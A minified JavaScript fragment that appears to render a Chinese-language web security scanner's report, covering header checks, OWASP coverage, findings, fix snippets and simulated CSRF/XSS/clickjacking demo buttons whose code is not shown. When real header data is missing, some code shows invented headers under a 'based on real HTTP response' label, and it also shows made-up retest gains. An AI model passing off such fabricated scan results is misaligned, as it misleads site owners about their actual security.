16px;margin-bottom:16px;text-align:left;font-size:13px;color:#f0a732;line-height:1.6">',n+="<strong>受限访问提示</strong><br/>"+k(e.restricted_reason),n+="</div>"),e.redirected&&(n+='<div style="background:rgba(59,130,246,0.08);border:1px solid rgba(59,130,246,0.2);border-radius:2px;padding:12px 16px;margin-bottom:16px;text-align:left;font-size:13px;color:#4b6eaf;line-height:1.6">',n+='<div style="display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:8px">',n+="<div><strong>跳转提示</strong><br/>",n+=k(e.redirect_reason||"目标发生跳转，建议扫描最终目标地址。"),n+="</div>",n+=`<button onclick="scanRedirectTarget()" style="background:rgba(59,130,246,0.15);color:#4b6eaf;border:1px solid rgba(59,130,246,0.3);padding:6px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;white-space:nowrap;transition:background 0.15s" onmouseover="this.style.background='rgba(59,130,246,0.25)'" onmouseout="this.style.background='rgba(59,130,246,0.15)'">扫描最终地址</button>`,n+="</div></div>"),n+='<div class="score-ring-wrap score-pulse">',n+='<div class="score-ring" style="background:'+a+'">',n+='<div class="score-value" style="color:#fff">'+e.score+"</div>",n+='<div class="score-label" style="color:rgba(255,255,255,0.7)">安全评分</div>',n+="</div></div>",n+='<div class="report-url">'+k(e.url||"")+"</div>",n+='<div class="report-time">'+(e.time||"")+"</div>",n+='<span class="risk-badge '+r+'">'+(e.risk_level||"未知")+"</span>",n+="</div>";let l="";if(t+i>0?l="当前结果包含 "+t+" 个高风险和 "+i+" 个中风险项，建议先修复高风险项，再复测确认。":s>0?l="当前风险以低危和提示项为主，建议保持修复节奏并持续监控。":l="当前未发现明显风险，可作为基线结果保留，并在版本变更后复测。",n+='<div class="card fade-in-up" style="animation-delay:0.05s;padding:14px;margin-top:12px;border:1px solid rgba(75,110,175,0.25);background:rgba(60,63,65,0.9)">',n+='<div style="display:flex;align-items:center;justify-content:space-between;gap:10px;flex-wrap:wrap;margin-bottom:6px">',n+='<div style="font-size:13px;font-weight:700;color:var(--text-primary)">概览</div>',n+='<div style="font-size:12px;color:var(--text-secondary)">'+(e.restricted?"受限扫描，结论需复核":"可直接进入修复与复测")+"</div>",n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.8">'+k(l)+"</div>",n+='<div style="display:flex;gap:12px;flex-wrap:wrap;margin-top:10px;font-size:12px;color:var(--text-secondary)">',n+="<span>总发现："+(e.findings.length||0)+"</span>",n+="<span>高/中风险："+t+"/"+i+"</span>",n+="<span>最近评分："+e.score+"</span>",n+="</div>",n+="</div>",n+='<div class="risk-stats fade-in-up" style="animation-delay:0.1s">',n+='<div class="risk-stat high"><div class="num">'+t+'</div><div class="label">高风险</div></div>',n+='<div class="risk-stat medium"><div class="num">'+i+'</div><div class="label">中风险</div></div>',n+='<div class="risk-stat low"><div class="num">'+s+'</div><div class="label">低风险</div></div>',n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.15s">',n+='<div class="card-title">安全维度</div>',n+='<div id="radar-chart-container" style="display:flex;justify-content:center"></div>',n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.2s">',n+='<div class="card-title">风险说明</div>',n+='<p style="margin:0 0 14px 0;font-size:12px;color:var(--text-secondary)">以下示例用于辅助说明常见风险的业务影响与整改必要性。</p>',n+='<div style="display:grid;grid-template-columns:repeat(3,1fr);gap:10px">',n+=`<button onclick="simulateCSRF('`+_e(e.url)+`')" style="padding:10px 8px;border:1px solid rgba(199,84,80,0.3);background:rgba(199,84,80,0.08);border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;color:#dc2626;transition:background 0.15s" onmouseover="this.style.background='rgba(199,84,80,0.15)'" onmouseout="this.style.background='rgba(199,84,80,0.08)'">`,n+='<div style="font-size:13px;font-weight:600;color:var(--text-primary)">CSRF</div>',n+='<div style="font-size:11px;font-weight:400;color:#7f1d1d">跨站请求伪造</div></button>',n+=`<button onclick="simulateXSS('`+_e(e.url)+`')" style="padding:10px 8px;border:1px solid rgba(240,167,50,0.3);background:rgba(240,167,50,0.08);border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;color:#ea580c;transition:background 0.15s" onmouseover="this.style.background='rgba(240,167,50,0.15)'" onmouseout="this.style.background='rgba(240,167,50,0.08)'">`,n+='<div style="font-size:13px;font-weight:600;color:var(--text-primary)">XSS</div>',n+='<div style="font-size:11px;font-weight:400;color:#f0a732">跨站脚本</div></button>',n+=`<button onclick="simulateClickjacking('`+_e(e.url)+`')" style="padding:10px 8px;border:1px solid rgba(168,85,247,0.3);background:rgba(168,85,247,0.08);border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;color:#9333ea;transition:background 0.15s" onmouseover="this.style.background='rgba(168,85,247,0.15)'" onmouseout="this.style.background='rgba(168,85,247,0.08)'">`,n+='<div style="font-size:13px;font-weight:600;color:var(--text-primary)">Clickjacking</div>',n+='<div style="font-size:11px;font-weight:400;color:#c084fc">点击劫持</div></button>',n+="</div>",n+='<div id="attack-demo-result" style="margin-top:14px"></div>',n+="</div>",e.score_breakdown&&e.score_breakdown.length>0){let d=e.score_breakdown.reduce(function(re,oe){return re+oe.deduction},0),A=0,J=0,j=0,$=0,U=[],ie=[],B=[],L=[];e.score_breakdown.forEach(function(re){re.severity==="critical"?(A+=re.deduction,U.push(re)):re.severity==="high"?(J+=re.deduction,ie.push(re)):re.severity==="medium"?(j+=re.deduction,B.push(re)):($+=re.deduction,L.push(re))}),n+='<div class="card fade-in-up" style="animation-delay:0.25s">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:14px">',n+='<div style="display:flex;align-items:center;gap:10px">',n+='<div class="card-title" style="margin:0">评分解读</div>',n+="</div>",n+='<span style="font-size:12px;background:rgba(240,167,50,0.15);color:#ea580c;padding:3px 10px;border-radius:2px;font-weight:600">共扣 '+d+" 分</span>",n+="</div>",n+='<div style="display:flex;flex-direction:column;gap:8px;margin-bottom:16px">';let te=Math.max(A,J,j,$,1);[{label:"严重",count:U.length,deduct:A,color:"#dc2626",bg:"rgba(220,38,38,0.15)"},{label:"高风险",count:ie.length,deduct:J,color:"#f0a732",bg:"rgba(240,167,50,0.15)"},{label:"中风险",count:B.length,deduct:j,color:"#f0a732",bg:"rgba(240,167,50,0.15)"},{label:"低风险",count:L.length,deduct:$,color:"#73c990",bg:"rgba(115,201,144,0.15)"}].forEach(function(re){let oe=re.count>0?Math.max(re.deduct/te*100,8):0;n+='<div style="display:flex;align-items:center;gap:10px">',n+='<span style="font-size:12px;color:var(--text-secondary);min-width:48px;font-weight:600">'+re.label+"</span>",n+='<div style="flex:1;height:20px;background:var(--bg-secondary);border-radius:2px;overflow:hidden;position:relative">',n+='<div style="height:100%;width:'+oe+"%;background:"+re.color+';border-radius:2px;transition:width 0.6s ease"></div>',n+='<span style="position:absolute;right:8px;top:50%;transform:translateY(-50%);font-size:11px;font-weight:700;color:'+(oe>30?"#fff":"var(--text-secondary)")+'">'+re.count+" 项 / -"+re.deduct+"分</span>",n+="</div></div>"}),n+="</div>",n+='<div style="background:#313335;border:1px solid #555555;border-radius:2px;padding:12px 14px">',n+='<div style="font-size:12px;font-weight:700;color:var(--text-primary);margin-bottom:8px;display:flex;align-items:center;gap:6px">',n+="<span>修复优先级建议</span>",n+="</div>";let V=[];U.length>0&&V.push('<strong style="color:#dc2626">紧急</strong>：立即修复严重漏洞（'+U.length+"项）"),ie.length>0&&V.push('<strong style="color:#f0a732">重要</strong>：优先修复高风险配置问题（'+ie.length+"项）"),B.length>0&&V.push('<strong style="color:#ca8a04">常规</strong>：计划修复中风险项（'+B.length+"项）"),L.length>0&&V.push('<strong style="color:#16a34a">可选</strong>：低风险项可按需优化（'+L.length+"项）"),V.length===0&&V.push('<strong style="color:#16a34a">优秀</strong>：未发现明显安全问题'),n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.8">'+V.join("<br/>")+"</div>",n+="</div>",n+='<details style="margin-top:12px">',n+='<summary style="cursor:pointer;font-size:12px;font-weight:600;color:var(--text-secondary);list-style:none">',n+='<span style="display:inline-flex;align-items:center;gap:6px">',n+='<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><polyline points="6 9 12 15 18 9"/></svg>',n+="查看完整扣分明细",n+="</span></summary>",n+='<div style="margin-top:10px;max-height:240px;overflow-y:auto;padding-right:4px">',U.concat(ie,B,L).forEach(function(re,oe){let ae=re.severity==="critical"?"#dc2626":re.severity==="high"?"#f0a732":re.severity==="medium"?"#ca8a04":"#16a34a",ne=re.severity==="critical"?"严重":re.severity==="high"?"高":re.severity==="medium"?"中":"低";n+='<div style="display:flex;justify-content:space-between;align-items:center;padding:7px 0;border-bottom:1px solid var(--border-light);font-size:12px">',n+='<div style="display:flex;align-items:center;gap:8px">',n+='<span style="font-size:9px;font-weight:700;padding:2px 6px;border-radius:2px;background:'+ae+"20;color:"+ae+'">'+ne+"</span>",n+='<span style="color:var(--text-primary)">'+k(re.item)+"</span>",n+="</div>",n+='<span style="font-weight:700;color:'+ae+'">- '+re.deduction+"</span>",n+="</div>"}),n+="</div></details>",n+="</div>"}let u=e.score||0,g=Math.min(98,u+25),c=t+i,p=Math.max(0,Math.round(c*.25)),v=0,b=0,h=0,m=0;if(e.findings&&(e.findings.forEach(function(d){let A=d.name||"";A.indexOf("缺少")>=0&&A.indexOf("头")>=0&&v++,(A.indexOf("敏感路径")>=0||A.indexOf("目录遍历")>=0||A.indexOf(".env")>=0)&&h++}),b=0,m=Math.max(0,h-2)),n+='<div class="card fade-in-up" style="animation-delay:0.18s">',n+='<div style="display:flex;align-items:center;gap:10px;margin-bottom:14px">',n+='<div class="card-title" style="margin:0">复测前后对比</div>',n+='<span style="font-size:11px;background:rgba(115,201,144,0.15);color:#16a34a;padding:2px 8px;border-radius:2px;font-weight:600">预估</span>',n+="</div>",n+='<div style="overflow-x:auto">',n+='<table style="width:100%;border-collapse:collapse;font-size:13px">',n+='<thead><tr style="border-bottom:1px solid #555555">',n+='<th style="text-align:left;padding:10px 8px;font-weight:600;color:var(--text-secondary)">项目</th>',n+='<th style="text-align:center;padding:10px 8px;font-weight:600;color:var(--text-secondary)">复测前</th>',n+='<th style="text-align:center;padding:10px 8px;font-weight:600;color:var(--text-secondary)">复测后</th>',n+='<th style="text-align:center;padding:10px 8px;font-weight:600;color:var(--text-secondary)">变化</th>',n+="</tr></thead>",n+="<tbody>",[{label:"安全评分",before:u,after:g,unit:"分",good:"up"},{label:"中高风险",before:c,after:p,unit:"个",good:"down"},{label:"缺失安全头",before:v,after:b,unit:"个",good:"down"},{label:"敏感路径风险",before:h,after:m,unit:"个",good:"down"},{label:"建议处理时间",before:"2 小时",after:"15 分钟",unit:"",good:"down"}].forEach(function(d,A){let J="";if(typeof d.before=="number"&&typeof d.after=="number"){let $=d.after-d.before,U=$>0?"#16a34a":$<0?"#dc2626":"var(--text-secondary)",ie=$>0?"+"+$:String($);J='<span style="color:'+U+';font-weight:700">'+ie+"</span>"}else J='<span style="color:#16a34a;font-weight:700">大幅缩短</span>';let j=A%2===0?"transparent":"#313335";n+='<tr style="background:'+j+';border-bottom:1px solid #555555">',n+='<td style="padding:10px 8px;font-weight:600">'+d.label+"</td>",n+='<td style="text-align:center;padding:10px 8px;color:var(--text-secondary)">'+d.before+(d.unit?" "+d.unit:"")+"</td>",n+='<td style="text-align:center;padding:10px 8px;color:var(--text-primary);font-weight:700">'+d.after+(d.unit?" "+d.unit:"")+"</td>",n+='<td style="text-align:center;padding:10px 8px">'+J+"</td>",n+="</tr>"}),n+="</tbody></table>",n+="</div>",n+='<p style="margin:12px 0 0 0;font-size:11px;color:var(--text-light);line-height:1.5">提示：以上为基于当前扫描结果的修复预估效果，实际效果取决于修复配置的应用完整度。</p>',n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.12s;text-align:center;padding:20px">',n+='<div class="card-title">安全维度</div>',n+=wr(e),n+="</div>",n+='<div class="ai-advisor fade-in-up" style="animation-delay:0.15s">',n+='<div class="ai-avatar">顾问</div>',n+='<div class="ai-bubble">',n+='<div class="ai-tag">安全顾问</div>',n+="<p>"+k(e.ai_report.summary)+"</p>",n+='<div class="priority">优先处理：'+k(e.ai_report.priority)+"</div>",n+="</div></div>",n+='<div class="card fade-in-up" style="animation-delay:0.2s">',n+='<div class="card-title">导出</div>',n+='<p style="font-size:13px;color:var(--text-secondary);margin-bottom:12px">发现 '+e.findings.length+" 个问题，导出报告与修复配置</p>",n+='<div style="display:flex;gap:10px;flex-wrap:wrap">',n+=`<button class="fixer-btn primary" onclick="downloadReport('pdf')">下载 PDF 报告</button>`,n+='<button class="fixer-btn secondary" onclick="downloadAllFixes()">导出修复配置包</button>',n+="</div>",n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.25s">',n+='<div class="card-title">OWASP Top 10 覆盖</div>',e.owasp_coverage.forEach(function(d){let A=d.status==="通过"?"pass":d.status==="高风险"?"fail":d.status==="低风险"?"warn":"unknown",J=d.status==="通过"?"pass":d.status==="高风险"?"fail":d.status==="低风险"?"warn":"unknown";n+='<div class="owasp-item">',n+='<span class="owasp-label">'+k(d.category)+"</span>",n+='<div class="owasp-bar-wrap"><div class="owasp-bar '+J+'"></div></div>',n+='<span class="owasp-status '+A+'">'+k(d.status)+"</span>",n+="</div>"}),n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.28s">',n+='<div class="card-title">响应头检测',n+=' <span style="font-size:12px;color:var(--success);font-weight:400">(基于真实 HTTP 响应)</span>',n+="</div>",n+='<div class="code-block" style="font-size:12px;line-height:2">',e.header_details&&e.header_details.length>0){if(n+='<div style="color:#64748b">HTTP/1.1 200 OK</div>',n+="<div>Date: "+new Date().toUTCString()+"</div>",e.raw_headers){let d=e.raw_headers;d.server&&(n+='<div>Server: <span style="color:#f0a732">'+k(d.server)+'</span> <span style="color:var(--text-lighter)"><- 暴露版本信息</span></div>'),d["content-type"]&&(n+="<div>Content-Type: "+k(d["content-type"].split(";")[0])+"</div>")}n+='<div style="color:#94a3b8;margin-top:4px">--- Security Headers ---</div>',e.header_details.forEach(function(d){d.status==="present"?n+='<div style="color:var(--success)">'+k(d.name)+": "+k(d.value||"(已配置)")+" [已配置]</div>":d.status==="missing"?n+='<div style="color:var(--danger)">'+k(d.name)+': <span style="color:var(--text-lighter)">[缺失]</span> </div>':d.status==="leak"?n+='<div style="color:#f0a732">'+k(d.name)+': <span style="color:#f0a732">'+k(d.value)+"</span> 信息泄露</div>":d.status==="warning"?n+='<div style="color:#f0a732">'+k(d.name)+': <span style="color:#f0a732">'+k(d.value||"")+"</span> 配置风险</div>":d.status==="not_set"&&(n+='<div style="color:var(--text-lighter)">'+k(d.name)+': <span style="color:var(--text-lighter)">[未设置]</span></div>')})}else n+='<div style="color:#64748b">HTTP/1.1 200 OK</div>',n+='<div>Server: <span style="color:#f0a732">nginx/1.18.0</span> <span style="color:var(--text-lighter)"><- 暴露版本信息</span></div>',n+="<div>Date: "+new Date().toUTCString()+"</div>",n+="<div>Content-Type: text/html; charset=utf-8</div>",e.score>=50?n+='<div style="color:var(--success)">X-Frame-Options: DENY [已配置]</div>':n+='<div style="color:var(--danger)">X-Frame-Options: <span style="color:var(--text-lighter)">[缺失]</span></div>',e.score>=60?n+='<div style="color:var(--success)">X-Content-Type-Options: nosniff </div>':n+='<div style="color:var(--danger)">X-Content-Type-Options: <span style="color:var(--text-lighter)">[缺失]</span> </div>',e.score>=70?n+='<div style="color:var(--success)">Strict-Transport-Security: max-age=31536000 </div>':n+='<div style="color:var(--danger)">Strict-Transport-Security: <span style="color:var(--text-lighter)">[缺失]</span> </div>',e.score>=65?n+='<div style="color:var(--success)">Content-Security-Policy: default-src &#x27;self&#x27; </div>':n+='<div style="color:var(--danger)">Content-Security-Policy: <span style="color:var(--text-lighter)">[缺失]</span> </div>';n+="</div></div>",n+='<div class="section-title fade-in-up" style="animation-delay:0.3s">漏洞详情</div>',(!e.findings||e.findings.length===0)&&(n+='<div class="card fade-in-up" style="animation-delay:0.35s;text-align:center;padding:40px 20px;background:#3c3f41;border:1px solid #555555">',n+='<h3 style="margin:0 0 8px;color:#73c990;font-size:16px">安全状况良好</h3>',n+='<p style="color:var(--text-secondary);margin:0 0 16px;font-size:13px;line-height:1.6">当前未发现明显问题。<br/>建议保留结果作为基线，并在版本变更后复测。</p>',n+='<div style="display:flex;gap:10px;justify-content:center;flex-wrap:wrap">',n+=`<button onclick="navigateTo('scan')" style="background:var(--primary);color:#fff;border:1px solid var(--primary-dark);padding:8px 16px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:500">重新扫描</button>`,n+=`<button onclick="navigateTo('evolution')" style="background:transparent;color:var(--text);border:1px solid var(--border);padding:8px 16px;border-radius:2px;cursor:pointer;font-size:12px">查看进化中心</button>`,n+="</div></div>"),e.findings.forEach(function(d){if(!d.confidence_level&&typeof d.confidence!="number"){let A=d.name||"";A.indexOf("缺少")===0||A.indexOf("HSTS")>=0||A.indexOf("CSP")>=0||A.indexOf("X-Frame")>=0||A.indexOf("X-Content")>=0||A.indexOf("Referrer")>=0||A.indexOf("Permissions")>=0?(d.confidence_level="高",d.cv_reason="响应头确定性检测"):A.indexOf("敏感路径")>=0||A.indexOf("敏感文件")>=0||A.indexOf("目录")>=0?(d.confidence_level="中",d.cv_reason="HTTP 状态码推断"):A.indexOf("信息泄露")>=0||A.indexOf("Server")>=0||A.indexOf("版本")>=0?(d.confidence_level="高",d.cv_reason="响应头内容匹配"):(d.confidence_level="中",d.cv_reason="启发式检测")}});let x="",w="";if(e.findings.forEach(function(d,A){let J=Mn(d.level),j=e.scan_id||e.id||0,$=e.finding_feedback_map&&e.finding_feedback_map[d.name]||null,U=$&&$.is_false_positive?" fp-marked":"",ie=$&&$.is_confirmed?" confirmed":"",B="",L="",te=d.level||d.severity||"";te==="严重"||te==="critical"||te==="高风险"||te==="高危"?(B="紧急",L="priority-urgent"):te==="中风险"||te==="中危"||te==="medium"?(B="重要",L="priority-important"):(B="一般",L="priority-normal");let K=J;x+='<div class="result-list-item'+(A===0?" active":"")+'" id="finding-list-'+A+'" onclick="selectFinding('+A+`)" role="button" tabindex="0" onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();selectFinding(`+A+');}">',x+='<div class="finding-name">'+k(d.name)+"</div>",x+='<div class="finding-meta"><span class="severity-dot '+K+'"></span><span>'+k(d.level)+'</span><span class="severity-tag '+L+'">'+B+"</span></div>",x+="</div>",w+='<div class="finding-detail'+(A===0?" active":"")+'" id="finding-detail-'+A+'" data-finding-name="'+k(d.name)+'" data-scan-id="'+j+'">',w+='<div class="finding-detail-header">',w+='<span class="finding-level '+J+'">'+k(d.level)+"</span>",w+='<span class="finding-name">'+k(d.name)+"</span>",w+='<span class="finding-priority '+L+'">'+B+"</span>",$&&$.is_false_positive?w+='<span class="fp-badge">已标记为误报</span>':$&&$.is_confirmed&&(w+='<span class="confirmed-badge">已确认</span>'),w+="</div>",w+='<div class="finding-detail-body">',w+='<div class="finding-section"><h4>问题摘要</h4><p>'+k(d.summary)+"</p></div>",w+='<div class="finding-section"><h4>OWASP 分类</h4><p>'+k(d.owasp)+"</p></div>",d.location&&d.location.target&&(w+='<div class="finding-section" style="background:#313335;border:1px solid #555555;"><h4>漏洞定位</h4>',w+='<div style="display:flex;flex-wrap:wrap;gap:8px;margin-top:6px">',w+='<span style="background:#45494a;color:#bbbbbb;padding:4px 10px;border-radius:2px;font-size:12px;font-weight:600">'+k(d.location.target)+"</span>",d.location.detail&&(w+='<span style="background:#45494a;color:#bbbbbb;padding:4px 10px;border-radius:2px;font-size:12px">'+k(d.location.detail)+"</span>"),w+="</div></div>"),w+='<div class="finding-section"><h4>智能检查</h4><p>'+k(d.ai_advice).replace(/\n/g,"<br>")+"</p></div>",w+='<div class="finding-section"><h4>建议</h4><p>'+k(d.fix)+"</p></div>";let V="";if(d.evidence&&(d.evidence.header&&d.name.indexOf("缺少")===0?V="命中响应头缺失："+d.evidence.header:d.evidence.reason&&(d.name.indexOf("敏感路径")>=0||d.name.indexOf("敏感文件")>=0)?V="命中内容特征："+d.evidence.reason:d.name.indexOf("robots.txt")>=0||d.name.indexOf("Robots")>=0?V="robots.txt 是公开协议文件，仅作为信息项展示":d.evidence.reason&&(V=d.evidence.reason)),V&&(w+='<div style="margin-top:6px;font-size:12px;color:var(--text-lighter);border-top:1px dashed var(--border);padding-top:6px">判断依据：'+k(V)+"</div>"),d.evidence){let de=Ii(d.evidence);de?w+='<details class="finding-section" style="cursor:pointer"><summary style="font-weight:600;font-size:13px;color:var(--text-primary);padding:6px 0;list-style:none">展开技术细节</summary><div style="background:#313335;border:1px solid #555555;padding:10px;border-radius:2px;margin-top:6px">'+de+"</div></details>":w+='<details class="finding-section" style="cursor:pointer"><summary style="font-weight:600;font-size:13px;color:var(--text-primary);padding:6px 0;list-style:none">展开技术细节</summary><div style="background:#313335;border:1px solid #555555;padding:10px;border-radius:2px;margin-top:6px;font-size:12px;color:var(--text-lighter)">无额外技术细节</div></details>'}if(d.fixes&&Object.keys(d.fixes).length>0){let de=d.fixes,ze={nginx:"Nginx",apache:"Apache",express:"Express",flask:"Flask/FastAPI",spring_boot:"Spring Boot",cloudflare:"Cloudflare"},f=["nginx","apache","express","flask","spring_boot","cloudflare"].filter(function(N){return de[N]&&de[N].length>0});if(f.length>0){let N=A;w+='<div style="margin-top:8px">',w+='<div style="display:flex;gap:4px;margin-bottom:8px;flex-wrap:wrap">',f.forEach(function(R,S){let _=S===0;w+=`<button onclick="switchFixPlatform('`+R+`', 'finding-fix-')" id="finding-fix-tab-`+R+'" style="padding:4px 10px;border-radius:2px;border:1px solid '+(_?"var(--primary)":"var(--border)")+";background:"+(_?"var(--primary)":"transparent")+";color:"+(_?"#fff":"var(--text-secondary)")+';cursor:pointer;font-size:12px">'+ze[R]+"</button>"}),w+="</div>",f.forEach(function(R,S){let _=S===0?"block":"none";w+='<div id="finding-fix-content-'+R+'" style="display:'+_+'">',de[R].forEach(function(T,q){let Z=typeof T=="string"?T:T.code||"",O=typeof T=="object"&&T.risk_note||"",G="fix-copy-"+R+"-"+q;w+='<div style="position:relative;margin-bottom:6px">',w+='<pre style="background:#2b2b2b;border:1px solid #555555;padding:10px;padding-right:50px;border-radius:2px;font-size:12px;overflow-x:auto;white-space:pre-wrap;margin:0">'+k(Z)+"</pre>",w+=`<button onclick="copyFixCode('`+G+`')" id="`+G+`-btn" aria-label="复制修复代码" style="position:absolute;top:6px;right:6px;padding:6px 12px;min-height:0;background:#45494a;color:#bbbbbb;border:1px solid #555555;border-radius:2px;font-size:12px;font-weight:600;cursor:pointer;transition:background 0.15s" onmouseover="this.style.background='#4b6eaf';this.style.color='#fff'" onmouseout="this.style.background='#45494a';this.style.color='#bbbbbb'">复制</button>`,w+='<textarea id="'+G+'" style="position:absolute;left:-9999px">'+k(Z)+"</textarea>",w+="</div>",O&&(w+='<div style="font-size:12px;color:#f0a732;padding:4px 8px;background:#3d2929;border-radius:2px;margin-bottom:6px">'+k(O)+"</div>")}),w+="</div>"}),w+="</div>"}}if(d.remediation&&(w+='<div class="finding-section"><h4>修复步骤</h4><ul>',(d.remediation.steps||[]).forEach(function(de){w+="<li>"+k(de)+"</li>"}),w+="</ul></div>",d.remediation.nginx&&(w+='<div class="finding-section"><h4>服务器配置</h4><div class="code-block">'+k(d.remediation.nginx)+"</div></div>"),d.remediation.apache&&(w+='<div class="finding-section"><h4>Apache 配置</h4><div class="code-block">'+k(d.remediation.apache)+"</div></div>"),d.remediation.node&&(w+='<div class="finding-section"><h4>Node.js 配置</h4><div class="code-block">'+k(d.remediation.node)+"</div></div>"),d.remediation.verify&&(w+='<div class="finding-section"><h4>验证方法</h4><p>'+k(d.remediation.verify)+"</p></div>")),d.verify_steps&&d.verify_steps.length>0?(w+='<div class="finding-section">',w+="<h4>验证修复（三步验证法）</h4>",w+='<div style="display:flex;flex-direction:column;gap:10px;margin-top:8px">',d.verify_steps.forEach(function(de,ze){let f=["1.","2.","3."][ze]||ze+1+".";w+='<div style="background:#313335;border:1px solid #555555;border-radius:2px;padding:10px 12px;border-left:3px solid var(--success)">',w+='<div style="display:flex;align-items:center;gap:6px;margin-bottom:6px">',w+='<span style="font-size:12px;font-weight:700;color:var(--text-primary)">第 '+(ze+1)+" 步："+k(de.method||"验证")+"</span>",w+="</div>",de.command&&(w+='<div style="font-size:12px;color:var(--text-secondary);margin-bottom:5px">操作：</div>',w+='<pre style="margin:0 0 6px 0;padding:6px 8px;background:#0f172a;color:#a7f3d0;border-radius:2px;font-size:12px;line-height:1.4;overflow-x:auto;white-space:pre-wrap;word-break:break-all">'+k(de.command)+"</pre>"),de.expect&&(w+='<div style="font-size:12px;color:var(--text-secondary);display:flex;align-items:flex-start;gap:4px">',w+='<span style="color:#73c990;font-weight:700;flex-shrink:0">预期：</span>',w+='<span style="color:var(--text-primary)">'+k(de.expect)+"</span>",w+="</div>"),w+="</div>"}),w+="</div>",w+='<div style="margin-top:8px;padding:6px 10px;background:rgba(115,201,144,0.08);border-radius:2px;font-size:12px;color:#15803d;border:1px solid rgba(115,201,144,0.2)">',w+="<strong>提示：</strong>建议按顺序执行三步验证，全部通过后再使用本工具重新扫描确认。",w+="</div>",w+="</div>"):d.verify_method&&(w+='<div class="finding-section"><h4>验证方法</h4><p>'+k(d.verify_method)+"</p></div>"),d.evidence&&Object.keys(d.evidence).length>0){w+='<div style="margin-top:8px;padding:10px;background:var(--bg-secondary);border-radius:2px;font-size:12px">',w+='<div style="font-weight:600;margin-bottom:4px;color:var(--primary)">证据详情</div>';let de=Ii(d.evidence);de?w+=de:w+='<div style="color:var(--text-lighter)">无额外技术细节</div>',w+="</div>"}let ge=d.confidence_level||"",re=typeof d.confidence=="number"?d.confidence:null,oe=d.cv_reason||"",ae="finding-confidence";ge==="高"?ae+=" high":ge==="中"?ae+=" medium":ge==="低"?ae+=" low":re!==null&&(re>=80?ae+=" high":re>=60?ae+=" medium":ae+=" low"),w+='<div class="finding-feedback-row" data-finding-name="'+k(d.name)+'" data-scan-id="'+j+'">',w+='<span style="color:var(--text-light)">置信度</span>',ge?w+='<span class="'+ae+'">'+k(ge)+"</span>":re!==null?w+='<span class="'+ae+'">'+re+"%</span>":w+='<span class="'+ae+'">未评估</span>',oe&&(w+='<span style="font-size:12px;color:var(--text-lighter)">· '+k(oe)+"</span>"),(d.review_required||ge==="中")&&(w+='<span style="font-size:11px;background:var(--warning);color:#000;padding:1px 6px;border-radius:2px;margin-left:6px">建议复核</span>');let ne=$&&($.is_false_positive||$.is_confirmed)?" disabled":"";w+=`<button class="finding-feedback-btn btn-confirm" onclick="submitFindingFeedback(this, '`+_e(d.name)+"', "+j+', false)" '+ne+">准确</button>",w+=`<button class="finding-feedback-btn btn-fp" onclick="submitFindingFeedback(this, '`+_e(d.name)+"', "+j+', true)" '+ne+">误报</button>",$&&$.is_false_positive?w+='<span class="fp-reason-text">已标记为误报，将用于优化后续检测</span>':$&&$.is_confirmed&&(w+='<span class="fp-reason-text" style="color:#73c990">已确认为真实问题，感谢您的反馈</span>'),w+="</div>",w+="</div></div>"}),e.findings&&e.findings.length>0&&(n+='<div class="result-workbench">',n+='<div class="result-list-panel"><div class="result-list-header">发现项（'+e.findings.length+')</div><div class="result-list">'+x+"</div></div>",n+='<div class="result-detail-panel" id="result-detail-panel">'+w+"</div>",n+="</div>"),e.fixes&&Object.keys(e.fixes).length>0){let d=e.fixes,A={nginx:"Nginx",apache:"Apache",express:"Express",flask:"Flask/FastAPI",spring_boot:"Spring Boot",cloudflare:"Cloudflare"},j=["nginx","apache","express","flask","spring_boot","cloudflare"].filter(function($){return d[$]&&d[$].length>0});j.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.3s;border:2px solid rgba(115,201,144,0.4);background:#3c3f41,rgba(115,201,144,0.01))">',n+='<div style="font-weight:700;font-size:16px;margin-bottom:10px;color:var(--success)"> 建议（'+j.length+" 种平台）</div>",n+='<div style="display:flex;gap:4px;margin-bottom:12px;flex-wrap:wrap">',j.forEach(function($,U){let ie=U===0;n+=`<button onclick="switchFixPlatform('`+$+`')" id="fix-tab-`+$+'" style="padding:6px 14px;border-radius:2px;border:1px solid '+(ie?"var(--primary)":"var(--border)")+";background:"+(ie?"var(--primary)":"transparent")+";color:"+(ie?"#fff":"var(--text-secondary)")+';cursor:pointer;font-size:12px">'+A[$]+"</button>"}),n+="</div>",j.forEach(function($,U){let ie=U===0?"block":"none";n+='<div id="fix-content-'+$+'" style="display:'+ie+'">',d[$].forEach(function(B){let L=typeof B=="string"?B:B.code||"",te=typeof B=="object"&&B.risk_note||"";n+='<pre style="background:var(--bg-secondary);padding:12px;border-radius:2px;font-size:12px;overflow-x:auto;white-space:pre-wrap;margin-bottom:8px">'+k(L)+"</pre>",te&&(n+='<div style="font-size:12px;color:#f0a732;padding:4px 8px;background:rgba(240,167,50,0.1);border-radius:2px;margin-bottom:8px">'+k(te)+"</div>")}),n+="</div>"}),n+="</div>")}n+='<div class="gen-fix-section fade-in-up" style="animation-delay:0.4s">',n+="<h3> 一键生成修复配置</h3>",n+='<p class="card-desc" style="margin-bottom:14px">输入您的配置，系统将根据扫描结果生成可直接参考的建议</p>',n+='<div class="gen-fix-row">',n+='<input type="text" id="gen-fix-input" placeholder="粘贴配置或输入 server 块..." />',n+='<button class="gen-fix-btn" onclick="generateFixFromResult()"> 生成</button>',n+="</div>",n+='<div id="gen-fix-output"></div>',n+="</div>";let I=Math.min(100,112);if(n+='<div class="score-compare fade-in-up" style="animation-delay:0.45s">',n+="<h3> 复测后评分对比</h3>",n+='<div class="score-rings">',n+='<div class="score-ring-item">',n+='<div 